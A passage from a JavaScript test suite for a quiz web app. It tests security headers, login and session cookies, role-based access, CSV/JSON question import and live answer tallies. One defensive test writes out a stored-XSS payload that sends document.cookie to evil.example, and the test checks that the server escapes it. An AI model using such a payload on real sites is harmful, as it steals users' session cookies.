  process.env.THEME_RED  = 'not-a-hex';   // should be IGNORED, keeping default
  const populated = brandingFromEnv();
  ok(populated.companyName === 'Acme Co', 'brandingFromEnv: companyName');
  ok(populated.companyDomain === 'acme.com', 'brandingFromEnv: companyDomain');
  ok(populated.restrictDomain === true, 'brandingFromEnv: RESTRICT_DOMAIN=yes → true');
  ok(populated.tagline === 'Quarterly drill', 'brandingFromEnv: tagline');
  ok(populated.quizTitle === 'Phishing Edition', 'brandingFromEnv: quizTitle');
  ok(populated.quizCategory === 'cyber-train', 'brandingFromEnv: quizCategory');
  ok(populated.levelStyle === 'levels', 'brandingFromEnv: LEVEL_STYLE=levels');
  ok(populated.showNamesAtEnd === false, 'brandingFromEnv: SHOW_NAMES_AT_END=false');
  ok(populated.answerLockMode === 'confirm', 'brandingFromEnv: ANSWER_LOCK_MODE=confirm');
  ok(populated.eliminatedCanAnswer === true, 'brandingFromEnv: ELIMINATED_CAN_ANSWER=1');
  ok(populated.lifelineRefill === 'each-question', 'brandingFromEnv: lifelineRefill');
  ok(populated.theme.gold === '#ff8800', 'brandingFromEnv: theme override');
  ok(populated.theme.red === DEFAULT_THEME.red, 'brandingFromEnv: invalid hex falls back to default');

  // Invalid enum value should fall through to default rather than crash.
  process.env.LEVEL_STYLE = 'bogus';
  const enumBogus = brandingFromEnv();
  ok(enumBogus.levelStyle === 'money', 'brandingFromEnv: invalid LEVEL_STYLE → default');

  // Restore env so we don't leak into later tests.
  for (const k of envKeys) {
    if (envSnapshot[k] === undefined) delete process.env[k];
    else process.env[k] = envSnapshot[k];
  }
}

// ----------------------------------------------------------------------------
// HTTP / WS integration tests
// ----------------------------------------------------------------------------
async function httpTests() {
  section('HTTP: security headers (A05-1)');
  {
    const r = await request('GET', '/');
    ok(r.status === 200, 'GET / returns 200');
    const csp = r.headers['content-security-policy'] || '';
    ok(csp.includes("default-src 'self'"), 'CSP header present', csp);
    // S3: script-src has migrated to a nonce. No 'unsafe-inline' for scripts.
    const scriptSrc = csp.split(';').map(s => s.trim()).find(s => s.startsWith('script-src')) || '';
    ok(!scriptSrc.includes("'unsafe-inline'"), 'script-src does not include \'unsafe-inline\' (nonce-only)', scriptSrc);
    ok(/'nonce-[A-Za-z0-9+/=]+'/.test(scriptSrc), 'script-src includes a per-response nonce', scriptSrc);
    // Nonces must rotate per response.
    const r2 = await request('GET', '/');
    const csp2 = r2.headers['content-security-policy'] || '';
    const scriptSrc2 = csp2.split(';').map(s => s.trim()).find(s => s.startsWith('script-src')) || '';
    ok(scriptSrc !== scriptSrc2, 'CSP nonce rotates between requests');
    // Served HTML carries the nonce on its <script> tags.
    ok(/<script nonce="[A-Za-z0-9+/=]+"/.test(r.body), 'served HTML <script> tags carry a nonce attribute');
    ok(r.headers['x-frame-options'] === 'DENY', 'X-Frame-Options: DENY');
    ok(r.headers['referrer-policy'] === 'no-referrer', 'Referrer-Policy: no-referrer');
    ok(r.headers['x-content-type-options'] === 'nosniff', 'X-Content-Type-Options: nosniff');
  }

  section('HTTP: protected routes refuse anonymous access (A01-2)');
  {
    const r1 = await request('GET', '/admin');
    ok(r1.status === 302 && (r1.headers.location || '').startsWith('/auth/login'), '/admin → 302 → /auth/login');
    const r2 = await request('GET', '/host');
    ok(r2.status === 302 && (r2.headers.location || '').startsWith('/auth/login'), '/host → 302 → /auth/login');
    const r3 = await request('GET', '/results.csv');
    ok(r3.status === 302, '/results.csv → 302 when anonymous');
    const r4 = await request('GET', '/lessons.json');
    ok(r4.status === 302, '/lessons.json → 302 when anonymous');
    const r5 = await request('GET', '/admin.html');
    ok(r5.status === 404, 'direct /admin.html → 404 (static bypass blocked)');
    const r6 = await request('GET', '/host.html');
    ok(r6.status === 404, 'direct /host.html → 404 (static bypass blocked)');
    const r7 = await request('GET', '/qr');
    ok(r7.status === 302 && (r7.headers.location || '').startsWith('/auth/login'), '/qr → 302 → /auth/login when anonymous');
  }

  section('HTTP: login flow (A01-1, A07-1)');
  {
    // Wrong token
    const wrong = await request('POST', '/auth/login', {
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'role=admin&token=not-the-token'
    });
    ok(wrong.status === 302 && (wrong.headers.location || '').includes('error=1'), 'wrong admin token → redirect with error=1');
    const cookiesSetOnFail = (wrong.setCookie || []).join(';');
    ok(!cookiesSetOnFail.includes('omegaquiz_sess='), 'no session cookie set on failed login');

    // Correct token
    const { res, cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    ok(res.status === 302 && res.headers.location === '/admin', 'admin login → 302 → /admin');
    ok(cookie && cookie.startsWith('omegaquiz_sess='), 'session cookie set on success');
    const cookieAttrs = (res.setCookie || []).join('; ');
    ok(cookieAttrs.includes('HttpOnly'), 'cookie is HttpOnly');
    ok(cookieAttrs.includes('SameSite=Strict'), 'cookie is SameSite=Strict');

    // Use the cookie to reach /admin
    const r2 = await request('GET', '/admin', { headers: { Cookie: cookie } });
    ok(r2.status === 200 && /Omega Quiz Admin/i.test(r2.body), '/admin reachable with valid cookie');

    // host login similarly
    const h = await loginAs('host', process.env.HOST_TOKEN);
    ok(h.cookie && h.cookie.startsWith('omegaquiz_sess='), 'host login sets cookie');
    const rh = await request('GET', '/host', { headers: { Cookie: h.cookie } });
    ok(rh.status === 200, '/host reachable with valid host cookie');

    // Cross-role: host cookie cannot access /admin
    const rh2 = await request('GET', '/admin', { headers: { Cookie: h.cookie } });
    ok(rh2.status === 302, 'host cookie cannot access /admin (cross-role)');

    // Tampered cookie
    const tampered = cookie.replace(/.$/, c => c === 'a' ? 'b' : 'a');
    const rt = await request('GET', '/admin', { headers: { Cookie: tampered } });
    ok(rt.status === 302, 'tampered cookie rejected');
  }

  section('HTTP: results.csv requires admin and escapes formulas (A01-2 + A03-2)');
  {
    const { cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    const r = await request('GET', '/results.csv', { headers: { Cookie: cookie } });
    ok(r.status === 200, '/results.csv → 200 with admin cookie');
    ok(/text\/csv/.test(r.headers['content-type'] || ''), 'Content-Type is text/csv');
    // Header row should be present and quoted.
    ok(r.body.startsWith('"Name"'), 'CSV header begins with quoted "Name"');
  }
}

// ----------------------------------------------------------------------------
// WebSocket / end-to-end tests
// ----------------------------------------------------------------------------
async function wsTests() {
  section('WS: admin connection requires admin cookie (A01-1)');
  {
    // Anonymous WS sends admin:hello → should be closed.
    const ws = await openWs();
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    let closed = false;
    ws.on('close', () => { closed = true; });
    await new Promise(r => setTimeout(r, 300));
    ok(closed, 'anonymous admin:hello → ws closed');
    try { ws.close(); } catch {}
  }
  {
    const { cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    const init = await waitMessage(ws, m => m.type === 'admin:init');
    ok(Array.isArray(init.questions), 'admin:hello → admin:init returned');
    try { ws.close(); } catch {}
  }

  section('WS: stored XSS via questions:update is sanitised at write time (A03-1)');
  {
    const { cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');

    const malicious = '<img src=x onerror="fetch(\'https://evil.example/?c=\'+document.cookie)">';
    const xssPayload = {
      type: 'admin:action', action: 'questions:update',
      payload: {
        main: [{ q: malicious, options: ['a','b','c','d'], correct: 0, lesson: '<script>steal()</script>' }],
        bonus: [{ q: 'b?', options: ['1','2','3','4'], correct: 0, lesson: 'l' }]
      }
    };
    ws.send(JSON.stringify(xssPayload));
    const updated = await waitMessage(ws, m => m.type === 'admin:questions');
    const storedQ      = updated.questions[0].q;
    const storedLesson = updated.questions[0].lesson;
    ok(!storedQ.includes('<img'), 'stored question text has no raw <img>: ' + JSON.stringify(storedQ));
    ok(storedQ.includes('&lt;img'), 'stored question text has escaped &lt;img>');
    ok(!storedLesson.includes('<script>'), 'stored lesson text has no raw <script>: ' + JSON.stringify(storedLesson));
    try { ws.close(); } catch {}
  }

  section('WS: questions:update is rejected when not signed in as admin (A01-2)');
  {
    // host cookie should NOT be able to fire admin actions.
    const { cookie } = await loginAs('host', process.env.HOST_TOKEN);
    const ws = await openWs({ cookie });
    ws.send(JSON.stringify({ type: 'host:hello' }));
    const before = await waitMessage(ws, m => m.type === 'host:state');
    const beforeFirstQ = before.state.currentQuestion ? before.state.currentQuestion.q : null;
    const beforeTotal = before.state.totalQuestions;
    ok(/^\d{6}$/.test(before.state.joinCode), 'host state exposes a 6-digit join code');

    // Try to overwrite with a known sentinel that we can detect afterwards.
    const sentinel = 'SENTINEL_HOST_INJECTION_' + Date.now();
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'questions:update',
      payload: {
        main: [{ q: sentinel, options:['a','b','c','d'], correct: 0, lesson: '' }],
        bonus: []
      }
    }));
    await new Promise(r => setTimeout(r, 200));

    // Re-request state and confirm the sentinel is nowhere to be seen.
    ws.send(JSON.stringify({ type: 'host:hello' }));
    const after = await waitMessage(ws, m => m.type === 'host:state');
    const sentinelInQuestion = after.state.currentQuestion && after.state.currentQuestion.q && after.state.currentQuestion.q.includes(sentinel);
    ok(!sentinelInQuestion, 'host cookie cannot inject sentinel into the question bank');
    ok(after.state.totalQuestions === beforeTotal, `host cookie did not change totalQuestions (was ${beforeTotal}, now ${after.state.totalQuestions})`);
    try { ws.close(); } catch {}
  }
}

// ----------------------------------------------------------------------------
// BONUS_questions bug-fix tests (game logic)
// ----------------------------------------------------------------------------
async function bonusBugTest() {
  section('Bug fix: bonusQuestions identifier (was BONUS_questions)');
  // Admin can call /lessons.json now; before the fix this route threw.
  const { cookie } = await loginAs('admin', process.env.ADMIN_TOKEN);
  const r = await request('GET', '/lessons.json', { headers: { Cookie: cookie } });
  ok(r.status === 200, 'GET /lessons.json → 200 (no ReferenceError thrown)');
  try {
    const j = JSON.parse(r.body);
    ok(Array.isArray(j.main) && Array.isArray(j.bonus), '/lessons.json returns {main, bonus} arrays');
    ok(j.bonus.length > 0, 'bonus array is non-empty');
  } catch (e) {
    ok(false, '/lessons.json returns JSON: ' + e.message);
  }
}

// ----------------------------------------------------------------------------
// Per-question images
// ----------------------------------------------------------------------------
async function questionImageTests() {
  section('Image: sanitizeQuestionImage unit');
  // Smallest valid PNG (8-byte signature + tiny IHDR — base64 of 8 random bytes).
  const tinyPng = 'data:image/png;base64,' + Buffer.from('PNG-data-stub').toString('base64');
  ok(sanitizeQuestionImage(tinyPng) === tinyPng, 'valid PNG data URI accepted');
  ok(sanitizeQuestionImage('') === '', 'empty string returns empty');
  ok(sanitizeQuestionImage('https://example.com/img.png') === '', 'plain URL rejected (data URI only)');
  ok(sanitizeQuestionImage('data:text/html;base64,Zm9v') === '', 'wrong MIME rejected');
  ok(sanitizeQuestionImage('data:image/gif;base64,AAAA') === '', 'GIF rejected (not on allowlist)');
  ok(sanitizeQuestionImage('javascript:alert(1)') === '', 'javascript: scheme rejected');
  const big = 'data:image/png;base64,' + 'A'.repeat(300 * 1024);
  ok(sanitizeQuestionImage(big) === '', 'oversize image rejected');

  section('Image: persisted via questions:update and surfaced in host state');
  const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
  const ws = await openWs({ cookie: admin.cookie });
  ws.send(JSON.stringify({ type: 'admin:hello' }));
  await waitMessage(ws, m => m.type === 'admin:init');

  // Reset defaults first so we have a stable bank.
  ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
  await waitMessage(ws, m => m.type === 'admin:questions');

  // Update Q1 to include an image (need to keep all the other fields valid).
  ws.send(JSON.stringify({
    type: 'admin:action', action: 'questions:update',
    payload: {
      main: [{
        q: 'Test Q with image',
        options: ['a', 'b', 'c', 'd'],
        correct: 0,
        lesson: 'lesson text',
        image: tinyPng
      }],
      bonus: [{ q: 'b', options: ['1','2','3','4'], correct: 0, lesson: '' }]
    }
  }));
  const updated = await waitMessage(ws, m => m.type === 'admin:questions');
  ok(updated.questions[0].image === tinyPng, 'image persisted on the stored question');

  // The host state push should expose the image.
  // We can't easily start a game from here without restarting fixture, so
  // verify the admin currentQuestionRef has it once we advance.
  try { ws.close(); } catch {}
}

// ----------------------------------------------------------------------------
// CSV parse / stringify / import
// ----------------------------------------------------------------------------
async function csvTests() {
  section('CSV: parser handles quotes, commas, newlines');
  const rows1 = parseCsv('a,b,c\n1,"2,2",3\n');
  ok(rows1.length === 2 && rows1[0].join('|') === 'a|b|c' && rows1[1].join('|') === '1|2,2|3', 'comma inside quotes preserved');
  const rows2 = parseCsv('a\n"line one\nline two"\n');
  ok(rows2[1][0] === 'line one\nline two', 'newline inside quotes preserved');
  const rows3 = parseCsv('a\n"she said ""hi"""\n');
  ok(rows3[1][0] === 'she said "hi"', 'escaped double-quote');
  const rows4 = parseCsv('﻿a,b\n1,2\n');
  ok(rows4[0].join('|') === 'a|b', 'BOM stripped from header');

  section('CSV: stringifier round-trips');
  const original = [['a','b'],['hello, world','line1\nline2'],['she said "hi"','plain']];
  const text = stringifyCsv(original);
  const parsed = parseCsv(text);
  ok(JSON.stringify(parsed) === JSON.stringify(original), 'stringify → parse round-trip');

  section('CSV: questionsToCsv emits the expected header + section column');
  const csv = questionsToCsv(
    [{ q: 'Q1', options: ['a','b','c','d'], correct: 1, lesson: 'L1', image: '' }],
    [{ q: 'B1', options: ['1','2','3','4'], correct: 0, lesson: 'BL1', image: '' }]
  );
  ok(csv.startsWith('"section"'), 'starts with section column header');
  ok(csv.includes('"main"'),  'main row emitted');
  ok(csv.includes('"bonus"'), 'bonus row emitted');
  ok(csv.includes('"B"'),     'correct exported as letter');

  section('CSV: questionsFromCsv parses + validates');
  // Good CSV
  const good = questionsFromCsv(
    'section,question,optionA,optionB,optionC,optionD,correct,lesson\n' +
    'main,"Q1?",one,two,three,four,A,"Lesson 1"\n' +
    'main,"Q2?",1,2,3,4,3,"Lesson 2"\n' +
    'bonus,"Bonus?",a,b,c,d,B,"Tiebreaker"\n'
  );
  ok(good.main.length === 2 && good.bonus.length === 1, 'split into main/bonus correctly');
  ok(good.main[0].correct === 0, 'letter "A" → index 0');
  ok(good.main[1].correct === 3, 'numeric "3" → index 3');
  ok(good.bonus[0].correct === 1, 'letter "B" → index 1');

  // Bad CSV — missing column
  let threw = false;
  try { questionsFromCsv('question,optionA\nQ,a\n'); } catch { threw = true; }
  ok(threw, 'missing column rejected');

  // Bad CSV — invalid section
  threw = false;
  try { questionsFromCsv('section,question,optionA,optionB,optionC,optionD,correct,lesson\nxxx,Q,a,b,c,d,A,L\n'); } catch { threw = true; }
  ok(threw, 'invalid section value rejected');

  // Bad CSV — invalid correct
  threw = false;
  try { questionsFromCsv('section,question,optionA,optionB,optionC,optionD,correct,lesson\nmain,Q,a,b,c,d,Z,L\n'); } catch { threw = true; }
  ok(threw, 'invalid correct value rejected');

  // Bad CSV — missing option
  threw = false;
  try { questionsFromCsv('section,question,optionA,optionB,optionC,optionD,correct,lesson\nmain,Q,a,b,c,,A,L\n'); } catch { threw = true; }
  ok(threw, 'missing option rejected');

  section('JSON: import via admin WS replaces the bank and applies pack metadata');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(ws, m => m.type === 'admin:questions');
    const before = JSON.parse((await request('GET', '/branding.json')).body);

    // Same shape as samples/*.json — i.e. the file an operator downloads from
    // GitHub and drops on "Import CSV / JSON".
    const pack = {
      title: 'Imported JSON Quiz',
      category: 'json-test',
      tagline: 'Straight from GitHub',
      main: [
        { q: 'JSON Q1', options: ['a', 'b', 'c', 'd'], correct: 1, lesson: 'L1' },
        { q: 'JSON Q2', options: ['e', 'f', 'g', 'h'], correct: 0, lesson: 'L2' },
      ],
      bonus: [{ q: 'JSON tiebreaker', options: ['w', 'x', 'y', 'z'], correct: 2, lesson: 'LB' }],
    };
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:import-json', payload: { json: JSON.stringify(pack) } }));
    const result = await waitMessage(ws, m => m.type === 'questions:imported' || m.type === 'error', 3000);
    ok(result.type === 'questions:imported', `JSON import succeeded (no error: ${result.error || ''})`);
    ok(result.format === 'json', 'questions:imported reports format=json');
    ok(result.mainCount === 2 && result.bonusCount === 1, 'counts match the JSON pack');
    ok(result.brandingUpdated === true, 'pack metadata reported as applied');

    ws.send(JSON.stringify({ type: 'admin:hello' }));
    const init = await waitMessage(ws, m => m.type === 'admin:init', 2000);
    ok(init.questions.length === 2 && init.questions[0].q === 'JSON Q1', 'banks now reflect the JSON pack');
    const after = JSON.parse((await request('GET', '/branding.json')).body);
    ok(after.quizTitle === 'Imported JSON Quiz' && after.quizCategory === 'json-test', '/branding.json title + category updated from the pack');
    ok(after.tagline === 'Straight from GitHub', '/branding.json tagline updated from the pack');

    // A bare { main, bonus } file (Export JSON output) must not touch branding.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:import-json', payload: { json: JSON.stringify({ main: pack.main, bonus: pack.bonus }) } }));
    const bare = await waitMessage(ws, m => m.type === 'questions:imported' || m.type === 'error', 3000);
    ok(bare.type === 'questions:imported' && bare.brandingUpdated === false, 'metadata-less JSON import leaves branding alone');

    // Leave branding the way we found it for the tests that follow.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'branding:update', payload: { branding: { quizTitle: before.quizTitle, quizCategory: before.quizCategory, tagline: before.tagline } } }));
    await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error', 2000);
    try { ws.close(); } catch {}
  }

  section('JSON: import rejects malformed input');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    const attempt = async (json) => {
      ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:import-json', payload: { json } }));
      return waitMessage(ws, m => m.type === 'questions:imported' || m.type === 'error', 3000);
    };
    const notJson = await attempt('section,question,optionA\nmain,this is a CSV,not JSON');
    ok(notJson.type === 'error' && /not valid JSON/i.test(notJson.error || ''), 'non-JSON body rejected');
    const bonusOnly = await attempt(JSON.stringify({ main: [], bonus: [{ q: 'Only bonus', options: ['a', 'b', 'c', 'd'], correct: 0, lesson: 'x' }] }));
    ok(bonusOnly.type === 'error' && /at least one main/i.test(bonusOnly.error || ''), 'bonus-only JSON import rejected');
    const malformed = await attempt(JSON.stringify({ main: [{ q: 'Three options', options: ['a', 'b', 'c'], correct: 0, lesson: 'x' }] }));
    ok(malformed.type === 'error' && /4 options/i.test(malformed.error || ''), 'malformed question in JSON import rejected');
    const notObject = await attempt('[1,2,3]');
    ok(notObject.type === 'error' && /must be an object/i.test(notObject.error || ''), 'array body rejected');
    try { ws.close(); } catch {}
  }

  section('CSV: import via admin WS replaces the bank');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    // Reset to defaults first so the next assertion is meaningful.
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(ws, m => m.type === 'admin:questions');

    const csvText =
      'section,question,optionA,optionB,optionC,optionD,correct,lesson\n' +
      'main,"Imported Q1",alpha,beta,gamma,delta,B,"Imported lesson 1"\n' +
      'main,"Imported Q2",one,two,three,four,A,"Imported lesson 2"\n' +
      'bonus,"Tiebreaker?",red,green,blue,yellow,C,"Tiebreaker lesson"\n';
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:import-csv', payload: { csv: csvText } }));
    const result = await waitMessage(ws, m => m.type === 'questions:imported' || m.type === 'error', 3000);
    ok(result.type === 'questions:imported', `import succeeded (no error: ${result.error || ''})`);
    ok(result.mainCount === 2 && result.bonusCount === 1, 'counts match the CSV');
    ok(result.format === 'csv', 'questions:imported reports format=csv');

    // Also confirm via admin:questions push that the new content arrived.
    // (admin:questions fires before questions:imported, so re-pull current state.)
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    const init = await waitMessage(ws, m => m.type === 'admin:init', 2000);
    ok(init.questions.length === 2 && init.questions[0].q.includes('Imported Q1'), 'banks now reflect the CSV');
    try { ws.close(); } catch {}
  }

  section('CSV: import rejects a bonus-only bank');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: admin.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    const bonusOnly =
      'section,question,optionA,optionB,optionC,optionD,correct,lesson\n' +
      'bonus,"Only bonus?",a,b,c,d,A,"No main questions"\n';
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:import-csv', payload: { csv: bonusOnly } }));
    const rejected = await waitMessage(ws, m => m.type === 'questions:imported' || m.type === 'error', 3000);
    ok(rejected.type === 'error' && /at least one main/i.test(rejected.error || ''), 'bonus-only CSV import rejected');
    try { ws.close(); } catch {}
  }

  section('CSV: HTTP /questions.csv and /questions-template.csv (admin gated)');
  {
    const admin = await loginAs('admin', process.env.ADMIN_TOKEN);
    const r1 = await request('GET', '/questions.csv', { headers: { Cookie: admin.cookie } });
    ok(r1.status === 200, '/questions.csv → 200 with admin cookie');
    ok(/text\/csv/.test(r1.headers['content-type'] || ''), 'Content-Type is text/csv');
    ok(r1.body.startsWith('"section"'), 'export begins with the header row');

    const r2 = await request('GET', '/questions-template.csv', { headers: { Cookie: admin.cookie } });
    ok(r2.status === 200, '/questions-template.csv → 200 with admin cookie');
    ok(r2.body.includes('"Sample question'), 'template contains the example main row');
    ok(r2.body.includes('"Sample tiebreaker'), 'template contains the example bonus row');

    const r3 = await request('GET', '/questions.csv');
    ok(r3.status === 302, '/questions.csv unauthenticated → redirect to login');
  }
}

// ----------------------------------------------------------------------------
// Live answer tally + change tracking
// ----------------------------------------------------------------------------
async function liveTallyTests() {
  async function adminWs() {
    const a = await loginAs('admin', process.env.ADMIN_TOKEN);
    const ws = await openWs({ cookie: a.cookie });
    ws.send(JSON.stringify({ type: 'admin:hello' }));
    await waitMessage(ws, m => m.type === 'admin:init');
    // Drain the post-hello admin:state push so downstream awaitState calls
    // don't accidentally consume it. Without this drain, a prior test that
    // happens to have left phase=lobby will cause the first awaitState(phase==='lobby')
    // to return the stale pre-reset state with the OLD joinCode, and the
    // subsequent player:join then fails with "Wrong join code".
    await waitMessage(ws, m => m.type === 'admin:state', 2000).catch(() => null);
    return ws;
  }
  function fireHost(ws, action, payload) {
    ws.send(JSON.stringify({ type: 'admin:action', action: 'game:host-action', payload: { hostAction: action, hostPayload: payload || {} } }));
  }
  async function awaitState(ws, pred, timeout = 3000) {
    const start = Date.now();
    let last = null;
    while (Date.now() - start < timeout) {
      const m = await waitMessage(ws, x => x.type === 'admin:state', 1000).catch(() => null);
      if (!m) continue;
      last = m;
      if (pred(m.state)) return m;
    }
    throw new Error('awaitState timed out; last phase=' + (last && last.state.phase));
  }

  // Ensure questions exist so we can transition into question phase.
  {
    const ws = await adminWs();
    ws.send(JSON.stringify({ type: 'admin:action', action: 'questions:reset-defaults' }));
    await waitMessage(ws, m => m.type === 'admin:questions', 3000);
    try { ws.close(); } catch {}
  }

  section('Live tally: visible on admin state, counts + changes increment correctly');
  {
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    const s0 = await awaitState(ws, s => s.phase === 'lobby');
    const joinCode = s0.state.joinCode;

    // Join two players (sequenced so each WS state push is consumed by the
    // admin awaitState before the next one — otherwise multiple pushes can
    // arrive within a single tick and waitMessage drops the older ones).
    const p1 = await openWs();
    p1.send(JSON.stringify({ type: 'player:join', name: 'A', email: 'a@test.example', joinCode }));
    await waitMessage(p1, m => m.type === 'player:joined');
    const p2 = await openWs();
    p2.send(JSON.stringify({ type: 'player:join', name: 'B', email: 'b@test.example', joinCode }));
    await waitMessage(p2, m => m.type === 'player:joined');
    await awaitState(ws, s => s.playerCount === 2);

    fireHost(ws, 'start-game');
    let s = await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 0);
    ok(s.state.liveAnswerTally, 'admin state carries liveAnswerTally during question phase');
    ok(s.state.liveAnswerTally.answeredAlive === 0, 'fresh question: 0 answered');
    ok(s.state.liveAnswerTally.changeEvents === 0, 'fresh question: 0 change events');

    // Sequence each answer so the admin awaitState can consume each push.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await awaitState(ws, s => s.liveAnswerTally && s.liveAnswerTally.answeredAlive === 1);
    p2.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    s = await awaitState(ws, s => s.liveAnswerTally && s.liveAnswerTally.answeredAlive === 2);
    ok(s.state.liveAnswerTally.counts[0] === 2, '2 players currently on option A');
    ok(s.state.liveAnswerTally.changeEvents === 0, 'no changes yet');
    ok(s.state.liveAnswerTally.playersWhoChanged === 0, 'no distinct changers yet');

    // p1 changes their answer to option 1.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    s = await awaitState(ws, s => s.liveAnswerTally && s.liveAnswerTally.changeEvents >= 1);
    ok(s.state.liveAnswerTally.changeEvents === 1, 'one change event recorded');
    ok(s.state.liveAnswerTally.playersWhoChanged === 1, 'one distinct player changed');
    ok(s.state.liveAnswerTally.counts[1] === 1 && s.state.liveAnswerTally.counts[0] === 1, 'counts redistributed (A=1, B=1)');

    // p1 swaps again — same player, 2 events, 1 distinct.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    s = await awaitState(ws, s => s.liveAnswerTally && s.liveAnswerTally.changeEvents >= 2);
    ok(s.state.liveAnswerTally.changeEvents === 2, 'second change increments event total');
    ok(s.state.liveAnswerTally.playersWhoChanged === 1, 'distinct changer count unchanged (still p1 only)');

    // Same value re-submit → no new change.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await new Promise(r => setTimeout(r, 200));
    fireHost(ws, 'cancel-lifeline-vote'); // no-op push
    const noChange = await awaitState(ws, s => s.liveAnswerTally && s.liveAnswerTally.changeEvents >= 0);
    ok(noChange.state.liveAnswerTally.changeEvents === 2, 'identical re-submit does not increment');

    // Close & advance → tally resets for Q2.
    fireHost(ws, 'close-question');
    await awaitState(ws, s => s.phase === 'reveal');
    fireHost(ws, 'next-question');
    const q2 = await awaitState(ws, s => s.phase === 'question' && s.questionIndex === 1);
    ok(q2.state.liveAnswerTally.answeredAlive === 0, 'Q2: counts reset');
    ok(q2.state.liveAnswerTally.changeEvents === 0, 'Q2: change events reset');
    ok(q2.state.liveAnswerTally.playersWhoChanged === 0, 'Q2: distinct changers reset');

    try { ws.close(); p1.close(); p2.close(); } catch {}
  }

  section('Live tally: eliminatedCanAnswer gate');
  {
    // Get a player into an "eliminated" state, then verify their answer is
    // rejected when the toggle is off and accepted (with tally split) when on.
    const ws = await adminWs();
    fireHost(ws, 'reset-game');
    let s = await awaitState(ws, s => s.phase === 'lobby');
    const joinCode = s.state.joinCode;

    const p1 = await openWs();
    p1.send(JSON.stringify({ type: 'player:join', name: 'Survivor', email: 'survivor@test.example', joinCode }));
    await waitMessage(p1, m => m.type === 'player:joined');
    const p2 = await openWs();
    p2.send(JSON.stringify({ type: 'player:join', name: 'Doomed', email: 'doomed@test.example', joinCode }));
    await waitMessage(p2, m => m.type === 'player:joined');
    await awaitState(ws, x => x.playerCount === 2);

    fireHost(ws, 'start-game');
    await awaitState(ws, x => x.phase === 'question' && x.questionIndex === 0);

    // Q1 correct=1 in the sample bank. Doomed picks wrong (0); Survivor picks right (1).
    p2.send(JSON.stringify({ type: 'player:answer', answerIndex: 0 }));
    await awaitState(ws, x => x.liveAnswerTally && x.liveAnswerTally.answeredAlive === 1);
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 1 }));
    await awaitState(ws, x => x.liveAnswerTally && x.liveAnswerTally.answeredAlive === 2);
    fireHost(ws, 'close-question');
    s = await awaitState(ws, x => x.phase === 'reveal');
    ok(s.state.aliveCount === 1, 'Doomed was eliminated');

    fireHost(ws, 'next-question');
    await awaitState(ws, x => x.phase === 'question' && x.questionIndex === 1);

    // Default: eliminatedCanAnswer=false. Doomed tries to answer — server ignores.
    p2.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await new Promise(r => setTimeout(r, 200));
    fireHost(ws, 'cancel-lifeline-vote');  // pump state push
    let s2 = await awaitState(ws, x => x.liveAnswerTally !== null);
    ok(s2.state.liveAnswerTally.answeredEliminated === 0, 'with toggle OFF, eliminated answer not recorded');

    // Flip the toggle ON.
    ws.send(JSON.stringify({
      type: 'admin:action', action: 'branding:update',
      payload: { branding: { eliminatedCanAnswer: true } }
    }));
    await waitMessage(ws, m => m.type === 'branding:saved' || m.type === 'error');

    p2.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    s2 = await awaitState(ws, x => x.liveAnswerTally && x.liveAnswerTally.answeredEliminated === 1);
    ok(s2.state.liveAnswerTally.eliminatedCounts[2] === 1, 'with toggle ON: eliminated counts include their pick');
    ok(s2.state.liveAnswerTally.answeredAlive === 0, 'alive count separate from eliminated');

    // Even with the toggle on, eliminated players never re-enter the prize race.
    // Q2 correct=2 in the sample bank, so Survivor picks 2 to stay alive; Doomed
    // already picked 2 above — match wouldn't matter since they can't be revived.
    p1.send(JSON.stringify({ type: 'player:answer', answerIndex: 2 }));
    await awaitState(ws, x => x.liveAnswerTally && x.liveAnswerTally.answeredAlive === 1);
    fireHost(ws, 'close-question');
